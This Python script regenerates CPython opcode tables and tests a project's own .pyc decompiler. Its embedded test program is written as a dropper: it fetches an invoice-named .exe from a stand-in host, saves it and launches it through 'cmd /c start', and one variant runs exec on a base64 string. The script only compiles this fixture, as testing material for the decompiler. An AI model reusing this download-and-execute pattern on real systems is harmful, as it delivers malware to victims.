"""Regenerate ``docutracex/parsers/pyc_opcodes.json`` and check the own .pyc reader.

The own bytecode reader (``docutracex/parsers/pyc_disasm.py``) needs the opcode
table of every CPython release it reads. They are facts of each interpreter's
``opcode`` module, so this script asks each interpreter for its own table and
then tests the reader against bytecode that interpreter produced.

Usage (from the repo root)::

    python scripts/pyc_opcodes.py                 # 2.7, 3.6 … 3.14, interpreters via uv
    python scripts/pyc_opcodes.py --python 2.7=/opt/py27/bin/python2.7 2.7
    python scripts/pyc_opcodes.py 3.15            # add / refresh one version
    python scripts/pyc_opcodes.py --check-only    # only the checks

Interpreters come from ``uv`` (``uv python install 3.15`` downloads one) or,
with ``--python 3.15=/path/to/python3.15``, from a path. uv has no 2.7 / 3.6 /
3.7: build them from the CPython sources (``git clone --branch v2.7.18
https://github.com/python/cpython``, ``./configure --prefix=… && make install``,
a few minutes each) and pass them with ``--python``. 3.0–3.5 build with
``CFLAGS="-O1 -fcommon -std=gnu99" ./configure && make python`` and run from the build tree with
``-S``: ``--python "3.4=/path/v3.4.10/python -S"`` (3.1's build crashes on current compilers, so
3.1 has no table).

Adding a new CPython (e.g. 3.15):
1. run ``python scripts/pyc_opcodes.py 3.15`` — the table is extracted and
   merged into the json;
2. add its first magic number to ``_FIRST_MAGIC`` in ``pyc_disasm.py``
   (``Lib/importlib/_bootstrap_external.py`` lists them);
3. read the report: ``# OPNAME`` lines are opcodes the stack simulation does
   not know yet (teach ``_Sim.run`` what each pushes / pops), errors mean the
   marshal or code-object layout changed (``_Reader._code``);
4. run ``pytest tests/test_pyc_disasm.py``.
"""

from __future__ import annotations

import argparse
import ast
import collections
import json
import re
import shlex
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
TABLE = ROOT / "docutracex" / "parsers" / "pyc_opcodes.json"
DEFAULT = ["2.7", "3.6", "3.7", "3.8", "3.9", "3.10", "3.11", "3.12", "3.13", "3.14"]
STDLIB_FILES = 120

# Runs INSIDE each target interpreter: prints its opcode table as json.
_EXTRACT = r'''
import opcode, sys
try:
    from importlib.util import MAGIC_NUMBER as M
except ImportError:                       # 2.7 / old 3.x
    import imp
    M = imp.get_magic()
d = {"opmap": dict((k, v) for k, v in opcode.opmap.items() if v < 256), "have_argument": opcode.HAVE_ARGUMENT,
     "hasjrel": sorted(opcode.hasjrel), "hasjabs": sorted(getattr(opcode, "hasjabs", [])),
     "cmp_op": list(opcode.cmp_op), "magic": M[0] | M[1] << 8}
ce = getattr(opcode, "_inline_cache_entries", None)
if isinstance(ce, dict):
    d["cache"] = dict((k, n) for k, n in ce.items() if n)
elif ce is not None:
    names = dict((v, k) for k, v in opcode.opmap.items())
    d["cache"] = dict((names[i], n) for i, n in enumerate(ce) if n and i in names)
nb = getattr(opcode, "_nb_ops", None)
if nb:
    d["nb_ops"] = [s for _, s in nb]
intr = getattr(opcode, "_intrinsic_1_descs", None)
if intr:
    d["intrinsic1"] = list(intr)
try:
    import json
    print(json.dumps(d))
except ImportError:                       # an old build tree without its extension modules (3.0: no math)
    print(repr(d))
'''

# Runs INSIDE each target interpreter: compiles a test program and part of its stdlib.
_COMPILE = r'''
import glob, os, py_compile, sys
try:
    import sysconfig
    std = sysconfig.get_paths()["stdlib"]
except Exception:                         # 3.0 / 3.1: no sysconfig
    std = os.path.dirname(os.__file__)
out, test, n = sys.argv[1], sys.argv[2], int(sys.argv[3])
py_compile.compile(test, cfile=os.path.join(out, "test.pyc"), dfile="test.py", doraise=True)
for f in sorted(glob.glob(os.path.join(std, "*.py")))[:n]:
    try:
        py_compile.compile(f, cfile=os.path.join(out, os.path.basename(f) + "c"), doraise=True)
    except Exception:
        pass
'''

_TEST = '''import os, base64
import urllib.request as ur
from subprocess import Popen, PIPE
URL = "http://cdn-update.example.net/invoice/factura-2026-0187.exe"
def fetch(path="C:/Users/Public/factura.exe"):
    data = ur.urlopen(URL, timeout=10).read()
    with open(path, "wb") as f:
        f.write(data)
    return path
class Loader:
    def run(self, p):
        Popen(["cmd", "/c", "start", p], stdout=PIPE, shell=True)
for k, v in {"a": 1}.items():
    print(f"{k}={v!r}")
'''
_EXPECT = ["import urllib.request as ur", "ur.urlopen(URL, timeout=10).read()", "with open(path, 'wb') as f:",
           "class Loader:", "def run(self, p):", "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)",
           "for k, v in {'a': 1}.items():"]
_TEST_PY2 = '''import os, base64
import urllib2 as ur
from subprocess import Popen, PIPE
URL = "http://cdn-update.example.net/invoice/factura-2026-0187.exe"
def fetch(path="C:/Users/Public/factura.exe"):
    data = ur.urlopen(URL, timeout=10).read()
    with open(path, "wb") as f:
        f.write(data)
    return path
class Loader:
    def run(self, p):
        Popen(["cmd", "/c", "start", p], stdout=PIPE, shell=True)
for k, v in {"a": 1}.items():
    print "%s=%r" % (k, v)
exec base64.b64decode("cHJpbnQgJ0ZhY3R1cmEgMjAyNi0wMTg3Jw==")
'''
_EXPECT_PY2 = ["import urllib2 as ur", "ur.urlopen(URL, timeout=10).read()", "with open(path, 'wb') as f:",
               "class Loader:", "def run(self, p):", "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)",
               "for k, v in {'a': 1}.items():", "print ('%s=%r' % (k, v))",
               "exec base64.b64decode('cHJpbnQgJ0ZhY3R1cmEgMjAyNi0wMTg3Jw==')"]


def interpreter(ver: str, given: dict[str, str]) -> list[str] | None:
    if ver in given:
        return shlex.split(given[ver])          # "PATH -S" for an uninstalled build tree
    try:
        subprocess.run(["uv", "python", "find", ver], check=True, capture_output=True, timeout=60)
    except (OSError, subprocess.SubprocessError):
        print(f"  {ver}: no interpreter (install it with `uv python install {ver}` or pass --python {ver}=PATH)")
        return None
    return ["uv", "run", "-q", "--no-project", "--python", ver, "python"]


def run_in(cmd: list[str], code: str, *args: str) -> str:
    with tempfile.NamedTemporaryFile("w", suffix=".py", delete=False) as fh:
        fh.write(code)
    try:
        return subprocess.run([*cmd, fh.name, *args], check=True, capture_output=True, text=True,
                              timeout=600).stdout
    finally:
        Path(fh.name).unlink(missing_ok=True)


def check(ver: str, cmd: list[str]) -> bool:
    sys.path.insert(0, str(ROOT))
    from docutracex.parsers import pyc_disasm

    with tempfile.TemporaryDirectory() as td:
        test = Path(td) / "test.py"
        py2 = ver.startswith("2.")
        old3 = not py2 and tuple(map(int, ver.split("."))) < (3, 6)   # no f-strings before 3.6
        test.write_text(_TEST_PY2 if py2 else _TEST.replace('print(f"{k}={v!r}")', 'print("%s=%r" % (k, v))')
                        if old3 else _TEST)
        out = Path(td) / "pyc"
        out.mkdir()
        run_in(cmd, _COMPILE, str(out), str(test), str(STDLIB_FILES))
        res = pyc_disasm.decompile((out / "test.pyc").read_bytes())
        missing = [e for e in (_EXPECT_PY2 if py2 else _EXPECT) if e not in res["source"]]
        errors, unknown = 0, collections.Counter()
        files = sorted(out.glob("*.pyc"))
        for f in files:
            r = pyc_disasm.decompile(f.read_bytes())
            errors += bool(r["error"])
            unknown.update(re.findall(r"^\s*# ([A-Z][A-Z0-9_]+) -?\d+$", r["source"], re.MULTILINE))
    ok = res["version"] == ver and not res["error"] and not missing and not errors
    print(f"  {ver}: {'OK' if ok else 'NEEDS WORK'} — read as {res['version']}, {len(files)} file(s), "
          f"{errors} error(s)" + (f", test error: {res['error']}" if res["error"] else ""))
    for e in missing:
        print(f"      missing in the test program: {e}")
    for op, n in unknown.most_common():
        print(f"      opcode not simulated yet: {op} ×{n}")
    return ok


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("versions", nargs="*", help="CPython versions (default: 3.8 … 3.14)")
    ap.add_argument("--python", action="append", default=[], metavar="VER=PATH",
                    help="interpreter for a version instead of uv")
    ap.add_argument("--check-only", action="store_true", help="do not touch the table")
    a = ap.parse_args()
    given = dict(p.split("=", 1) for p in a.python)
    versions = a.versions or DEFAULT
    table = json.loads(TABLE.read_text(encoding="utf-8")) if TABLE.is_file() else {}
    cmds = {}
    for ver in versions:
        cmd = interpreter(ver, given)
        if cmd:
            cmds[ver] = cmd
    if not a.check_only:
        print("extracting opcode tables")
        for ver, cmd in cmds.items():
            raw = run_in(cmd, _EXTRACT)
            table[ver] = json.loads(raw) if raw.lstrip().startswith("{\"") else ast.literal_eval(raw.strip())
            print(f"  {ver}: {len(table[ver]['opmap'])} opcodes, magic {table[ver]['magic']}")
        TABLE.write_text(json.dumps(table, separators=(",", ":"), sort_keys=True), encoding="utf-8")
        print(f"  wrote {TABLE.relative_to(ROOT)}")
    print("checking the reader")
    bad = [ver for ver, cmd in cmds.items() if ver in table and not check(ver, cmd)]
    for ver in cmds:
        if ver not in table:
            print(f"  {ver}: not in the table (run without --check-only)")
            bad.append(ver)
    return 1 if bad or len(cmds) < len(versions) else 0


if __name__ == "__main__":
    sys.exit(main())
